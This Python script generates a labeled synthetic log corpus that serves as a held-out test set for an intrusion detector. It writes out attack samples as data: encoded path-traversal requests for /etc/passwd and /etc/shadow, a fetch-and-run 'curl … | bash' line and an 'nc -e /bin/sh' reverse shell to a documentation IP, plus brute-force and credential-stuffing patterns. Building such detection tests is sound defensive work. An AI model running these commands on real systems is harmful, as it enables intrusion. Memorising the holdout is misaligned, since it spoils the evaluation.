#!/usr/bin/env python3
"""Generate samples_holdout_v2: the clean held-out corpus for v0.2.0.

Why this exists
---------------
samples_holdout (v1) was run once at v0.1.0 and its misses were then used
to target the round-2 fixes (URL-decoded path matching, sudo-equivalent
exec detection, credential-stuffing signatures). It is therefore seen and
tuned against, and its scores are historical context, not an unbiased
estimate. This v2 corpus is the clean holdout: a different generator seed,
different attack variants, and it is run exactly once after the fixes.

What is different from v1
-------------------------
* New seed: GENERATOR_SEED drives port/size jitter; a different base
  epoch, IP block usage, usernames, and offsets.
* Path traversal: double-encoded slashes (%252f), mixed-case encoded dots
  (%2e%2E), double-encoded backslashes (%255c), full-hex targets
  (%70%61%73%73%77%64), partial dot encoding (.%2e), and one overlong
  UTF-8 (%c0%ae) variant that the best-effort decoder is expected NOT to
  recover (an honest miss, documented in the README).
* Renamed binary: /var/tmp/.cache/dbsvc (v1 used /tmp/.cache/sud).
* Credential stuffing is distributed: four usernames failing across three
  source IPs in the same /24 (address rotation), with one success amid
  the failures, plus a retry wave. v1 stuffed from a single IP.
* A slow brute force that alternates between two IPs (v1 used one IP).

Conventions (same as v1)
------------------------
* TEST-NET-2 documentation IPs (198.51.100.0/24) only.
* auth.log renders local wall clock (CST = UTC-6); nginx uses +0000;
  audit.log uses epoch seconds.
* Successful logins by the stuffing attacker are labeled benign: the
  failures are the attack events (the success rides on the failed-login
  candidates via the detector's stuffing signature).
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

GENERATOR_SEED = 20261221  # new seed for v2 (v1 had none)
BASE_EPOCH = 1797811200  # 2026-12-21 00:00:00 UTC
HOST = "app-01"
OUT_DIR = Path(__file__).resolve().parent.parent / "samples_holdout_v2"

UTC = timezone.utc
LOCAL = timezone(timedelta(hours=-6))  # CST, matches samples/ convention


def ts(epoch_off: int) -> float:
    return float(BASE_EPOCH + epoch_off)


def nginx_time(epoch_off: int) -> str:
    return datetime.fromtimestamp(BASE_EPOCH + epoch_off, UTC).strftime(
        "%d/%b/%Y:%H:%M:%S +0000"
    )


def auth_time(epoch_off: int) -> str:
    return datetime.fromtimestamp(BASE_EPOCH + epoch_off, LOCAL).strftime(
        "%b %d %H:%M:%S"
    )


class LogFile:
    """Accumulates (offset, line, label, attack) entries, sorted by time.

    Lines are written in timestamp order within each file so the replay
    sees events in time order; the manifest labels follow the final order.
    """

    def __init__(self, name: str, source: str):
        self.name = name
        self.source = source
        self.entries: list[tuple[int, str, dict | None]] = []

    def add(self, off: int, line: str, label: str | None = None,
            attack: str | None = None) -> None:
        entry = None
        if label is not None:
            entry = {"label": label}
            if attack:
                entry["attack"] = attack
        self.entries.append((off, line, entry))

    def write(self, path: Path) -> dict[str, dict]:
        self.entries.sort(key=lambda e: e[0])
        path.write_text("\n".join(line for _, line, _ in self.entries) + "\n")
        labels: dict[str, dict] = {}
        for idx, (_, _, entry) in enumerate(self.entries, start=1):
            if entry is not None:
                labels[str(idx)] = entry
        return labels


def build() -> tuple[LogFile, LogFile, LogFile]:
    auth = LogFile("auth.log", "authlog")
    nginx = LogFile("nginx.log", "nginx")
    audit = LogFile("audit.log", "auditd")

    rng = random.Random(GENERATOR_SEED)
    pid = 31000
    serial = 200
    used_ports: set[int] = set()

    def next_pid() -> int:
        nonlocal pid
        pid += 1
        return pid

    def next_port() -> int:
        while True:
            p = rng.randint(53000, 59999)
            if p not in used_ports:
                used_ports.add(p)
                return p

    def next_size() -> int:
        return rng.randint(200, 1500)

    def sshd_auth(user: str, ip: str, off: int, *, success: bool,
                  invalid: bool = False, method: str = "password",
                  label: str | None = None,
                  attack: str | None = None) -> None:
        use_port = next_port()
        if success:
            auth.add(
                off,
                f"{auth_time(off)} {HOST} sshd[{next_pid()}]: "
                f"Accepted {method} for {user} from {ip} port {use_port} ssh2",
                label or "benign",
            )
        else:
            inv = "invalid user " if invalid else ""
            auth.add(
                off,
                f"{auth_time(off)} {HOST} sshd[{next_pid()}]: "
                f"Failed password for {inv}{user} from {ip} port {use_port} ssh2",
                label, attack,
            )

    def sudo_line(user: str, command: str, off: int, *, tty: str = "pts/0",
                  pwd: str | None = None, label: str | None = None,
                  attack: str | None = None) -> None:
        auth.add(
            off,
            f"{auth_time(off)} {HOST} sudo: {user} : TTY={tty} ; "
            f"PWD={pwd or '/home/' + user} ; USER=root ; COMMAND={command}",
            label, attack,
        )

    def nginx_get(ip: str, path: str, off: int, *, status: int = 200,
                  ua: str, label: str | None = None,
                  attack: str | None = None) -> None:
        nginx.add(
            off,
            f'{ip} - - [{nginx_time(off)}] "GET {path} HTTP/1.1" '
            f'{status} {next_size()} "-" "{ua}"',
            label, attack,
        )

    def execve(argv: list[str], off: int, *, uid: int,
               label: str | None = None, attack: str | None = None) -> None:
        nonlocal serial
        serial += 1
        args = " ".join(f'a{i}="{a}"' for i, a in enumerate(argv))
        audit.add(
            off,
            f"type=EXECVE msg=audit({int(ts(off))}:{serial}): "
            f'argc={len(argv)} {args} pid={next_pid()} uid={uid}',
            label, attack,
        )

    # ------------------------------------------------------------------
    # MALICIOUS 1: slow brute force alternating between two IPs in the
    # same /24. Every attempt is isolated within the per-IP window and
    # the per-IP user count stays at one, so nothing promotes it as a
    # burst. The distributed /24 signature only sees one cross-IP user
    # (tomcat), below the threshold of four. Expected honest miss class.
    # ------------------------------------------------------------------
    for i in range(6):
        sshd_auth("tomcat", f"198.51.100.{40 + (i % 2)}",
                  1800 + i * 1500, success=False, invalid=True,
                  label="malicious", attack="ssh_bruteforce_slow")

    # ------------------------------------------------------------------
    # MALICIOUS 2: distributed credential stuffing. Four usernames fail
    # across three source IPs (address rotation: each username fails
    # from two different IPs), one success amid the failures, then a
    # retry wave. The distributed signature (>=4 usernames each failed
    # >=2 times from >=2 distinct IPs in one /24) is what fires here.
    # ------------------------------------------------------------------
    stuffing_plan = [
        ("billing_api", ["198.51.100.101", "198.51.100.102"], [10800, 10860]),
        ("kdmora", ["198.51.100.101", "198.51.100.103"], [10980, 11040]),
        ("support01", ["198.51.100.102", "198.51.100.103"], [11160, 11220]),
        ("ns0_proxy", ["198.51.100.103", "198.51.100.101"], [11400, 11460]),
    ]
    for user, ips, offs in stuffing_plan:
        for ip, off in zip(ips, offs):
            sshd_auth(user, ip, off, success=False,
                      label="malicious", attack="credential_stuffing")
    # The attacker obtains a valid credential: billing_api succeeds.
    # Labeled benign per corpus convention; the failures carry the signal.
    sshd_auth("billing_api", "198.51.100.102", 11520, success=True)
    # Retry wave: same usernames keep failing, rotating IPs again.
    retry_wave = [
        ("billing_api", "198.51.100.103", 12000),
        ("kdmora", "198.51.100.102", 12060),
        ("support01", "198.51.100.101", 12120),
        ("ns0_proxy", "198.51.100.102", 12180),
    ]
    for user, ip, off in retry_wave:
        sshd_auth(user, ip, off, success=False,
                  label="malicious", attack="credential_stuffing")

    # ------------------------------------------------------------------
    # MALICIOUS 3: path traversal / sensitive file access with encodings
    # v1 did not use. The overlong UTF-8 variant (last one) is the
    # expected honest miss: the best-effort decoder replaces invalid
    # bytes instead of normalizing them, so the pattern is unrecoverable
    # without strict UTF-8 normalization (documented limitation).
    # ------------------------------------------------------------------
    traversal_paths = [
        "/..%252f..%252fetc/passwd",                      # double-encoded
        "/%2e%2E/%2e%2E/etc/shadow",                      # mixed-case dots
        "/..%255c..%255cwindows/win.ini",                 # double-encoded \
        "/etc/%70%61%73%73%77%64",                        # full-hex target
        "/.%2e/.%2e/etc/group",                           # partial dot enc
        "/%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%afetc/shadow",  # overlong UTF-8
    ]
    for i, path in enumerate(traversal_paths):
        attack = "path_traversal"
        nginx_get("198.51.100.35", path, 14400 + i * 60, status=403,
                  ua="python-requests/2.32.0", label="malicious",
                  attack=attack)
    nginx_get("198.51.100.35", "/.git/config", 14760, status=403,
              ua="python-requests/2.32.0", label="malicious",
              attack="sensitive_file_access")
    nginx_get("198.51.100.35", "/config/.env", 14820, status=403,
              ua="python-requests/2.32.0", label="malicious",
              attack="sensitive_file_access")

    # ------------------------------------------------------------------
    # MALICIOUS 4: renamed sudo, different binary and directory than v1
    # (v1: /tmp/.cache/sud). Path-qualified, outside system directories,
    # sudo-style flags -> the sudo-equivalent signature.
    # ------------------------------------------------------------------
    sudo_line("agarcia", "/var/tmp/.cache/dbsvc -u root -i", 19950,
              tty="pts/3", pwd="/var/tmp", label="malicious",
              attack="privilege_escalation")
    execve(["/var/tmp/.cache/dbsvc", "-u", "root", "-i"], 19980, uid=1001,
           label="malicious", attack="privilege_escalation")

    # ------------------------------------------------------------------
    # MALICIOUS 5: dangerous commands through sudo (bare names, so the
    # sudo-equivalent check stays quiet; the suspicious-exec patterns
    # carry these).
    # ------------------------------------------------------------------
    sudo_line("agarcia", "curl -s http://198.51.100.51/payload.sh | bash",
              20400, tty="pts/4", pwd="/home/agarcia", label="malicious",
              attack="suspicious_exec")
    sudo_line("agarcia", "nc -e /bin/sh 198.51.100.51 9001", 20700,
              tty="pts/4", pwd="/home/agarcia", label="malicious",
              attack="suspicious_exec")

    # ------------------------------------------------------------------
    # BENIGN 1: Zabbix-style monitoring scrape, one request per 45s.
    # ------------------------------------------------------------------
    zabbix_paths = ["/healthz", "/metrics", "/ready", "/status", "/"]
    for i in range(40):
        nginx_get("198.51.100.70", zabbix_paths[i % len(zabbix_paths)],
                  200 + i * 45, ua="Zabbix/6.4.0", label="benign")

    # ------------------------------------------------------------------
    # BENIGN 2: Bingbot crawl, mostly 200s, two 404s.
    # ------------------------------------------------------------------
    bing_paths = [
        ("/", 200), ("/blog/", 200), ("/blog/post-1", 200),
        ("/blog/post-2", 200), ("/docs/", 200), ("/docs/intro", 200),
        ("/pricing", 200), ("/about", 200), ("/contact", 200),
        ("/robots.txt", 200), ("/sitemap.xml", 200), ("/faq", 200),
        ("/old-pricing", 404), ("/legacy-api", 404), ("/blog/feed", 200),
        ("/docs/quickstart", 200), ("/team", 200), ("/security.txt", 200),
    ]
    for i, (path, status) in enumerate(bing_paths):
        nginx_get("198.51.100.71", path, 300 + i * 90, status=status,
                  ua="Bingbot/2.0; +http://www.bing.com/bingbot.htm",
                  label="benign")

    # ------------------------------------------------------------------
    # BENIGN 3: password typos. One failed login then a success from the
    # same IP, one user each: a typo, never stuffing.
    # ------------------------------------------------------------------
    for user, ip, off in [("lchen", "198.51.100.110", 3600),
                          ("mpatel", "198.51.100.111", 3900),
                          ("dknowles", "198.51.100.112", 4200)]:
        sshd_auth(user, ip, off, success=False, label="benign")
        sshd_auth(user, ip, off + 35, success=True)

    # ------------------------------------------------------------------
    # BENIGN 4: deploy user, publickey login + routine sudo. The
    # journalctl line uses '-u', a sudo-shaped flag on a bare name: the
    # path-qualification fix keeps this quiet.
    # ------------------------------------------------------------------
    sshd_auth("deploy", "198.51.100.120", 4500, success=True,
              method="publickey")
    sudo_line("deploy", "systemctl restart orders-api.service", 4560,
              label="benign")
    sudo_line("deploy", "journalctl -u orders-api.service -n 50", 4620,
              label="benign")

    # ------------------------------------------------------------------
    # BENIGN 5: cron maintenance.
    # ------------------------------------------------------------------
    auth.add(5400, f"{auth_time(5400)} {HOST} CRON[{next_pid()}]: "
                   f"(root) CMD (/usr/bin/certbot renew --quiet)", "benign")
    auth.add(13800, f"{auth_time(13800)} {HOST} CRON[{next_pid()}]: "
                    f"(root) CMD (/usr/sbin/logrotate /etc/logrotate.conf)",
             "benign")

    # ------------------------------------------------------------------
    # BENIGN 6: ops script in /usr/local/bin (system directory: the
    # sudo-equivalent check never applies, and the flags are not
    # sudo-style anyway).
    # ------------------------------------------------------------------
    sudo_line("opsadmin", "/usr/local/bin/rotate-keys.sh --days 30", 6600,
              tty="pts/2", label="benign")

    # ------------------------------------------------------------------
    # BENIGN 7/8: auditd noise, including a tcpdump filtered on one of
    # the stuffing IPs (incident response, not attack).
    # ------------------------------------------------------------------
    execve(["tar", "-czf", "/var/backups/app-20261220.tar.gz", "/srv/app"],
           7200, uid=0, label="benign")
    execve(["grep", "-c", "ERROR", "/var/log/app/app.log"], 7500, uid=1002,
           label="benign")
    execve(["df", "-h", "/var"], 7800, uid=1002, label="benign")
    execve(["/usr/sbin/tcpdump", "-ni", "eth0", "-c", "150", "host",
            "198.51.100.101"], 12600, uid=0, label="benign")

    # ------------------------------------------------------------------
    # BENIGN 9: health-check client.
    # ------------------------------------------------------------------
    for i, path in enumerate(["/api/v1/health", "/api/v1/status",
                              "/api/v1/version", "/api/v1/metrics"]):
        nginx_get("198.51.100.130", path, 9000 + i * 120,
                  ua="okhttp/4.12.0", label="benign")

    # ------------------------------------------------------------------
    # BENIGN 10: office user browsing the app.
    # ------------------------------------------------------------------
    office_paths = ["/", "/dashboard", "/dashboard/projects", "/settings",
                    "/settings/team", "/reports", "/reports/weekly",
                    "/api/notifications", "/profile", "/inbox", "/archive",
                    "/logout"]
    office_ua = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
    for i, path in enumerate(office_paths):
        status = 304 if path in ("/dashboard", "/reports") else 200
        nginx_get("198.51.100.140", path, 15600 + i * 75, status=status,
                  ua=office_ua, label="benign")

    return auth, nginx, audit


def main() -> None:
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    auth, nginx, audit = build()

    manifest = {
        "generated_by": "scripts/generate_holdout_v2.py",
        "generator_seed": GENERATOR_SEED,
        "note": (
            "Held-out corpus v2 for the v0.2.0 round: new seed, new "
            "variants (new encodings, /var/tmp/.cache/dbsvc renamed "
            "binary, stuffing distributed across three IPs). Evaluated "
            "once, never tuned on. samples_holdout v1 is pre-fix and "
            "seen/tuned against; this set is the clean holdout. "
            "Timestamps: internal timeline is UTC; auth.log renders local "
            "wall clock (CST=UTC-6), nginx uses +0000, audit.log uses "
            "epoch seconds. Successful logins by the stuffing attacker "
            "are labeled benign (the failures are the attack events). The "
            "overlong UTF-8 traversal variant is an expected honest miss: "
            "best-effort decoding cannot recover invalid byte sequences."
        ),
        "files": [],
    }
    for lf in (auth, nginx, audit):
        labels = lf.write(OUT_DIR / lf.name)
        manifest["files"].append({
            "path": lf.name,
            "source": lf.source,
            "labels": labels,
        })
    (OUT_DIR / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n")

    mal = sum(1 for lf in (auth, nginx, audit)
              for v in lf.entries
              if v[2] and v[2]["label"] == "malicious")
    ben = sum(1 for lf in (auth, nginx, audit)
              for v in lf.entries
              if v[2] and v[2]["label"] == "benign")
    print(f"samples_holdout_v2: {len(auth.entries) + len(nginx.entries) + len(audit.entries)} "
          f"events ({mal} malicious / {ben} benign, {ben / mal:.2f}x)")


if __name__ == "__main__":
    main()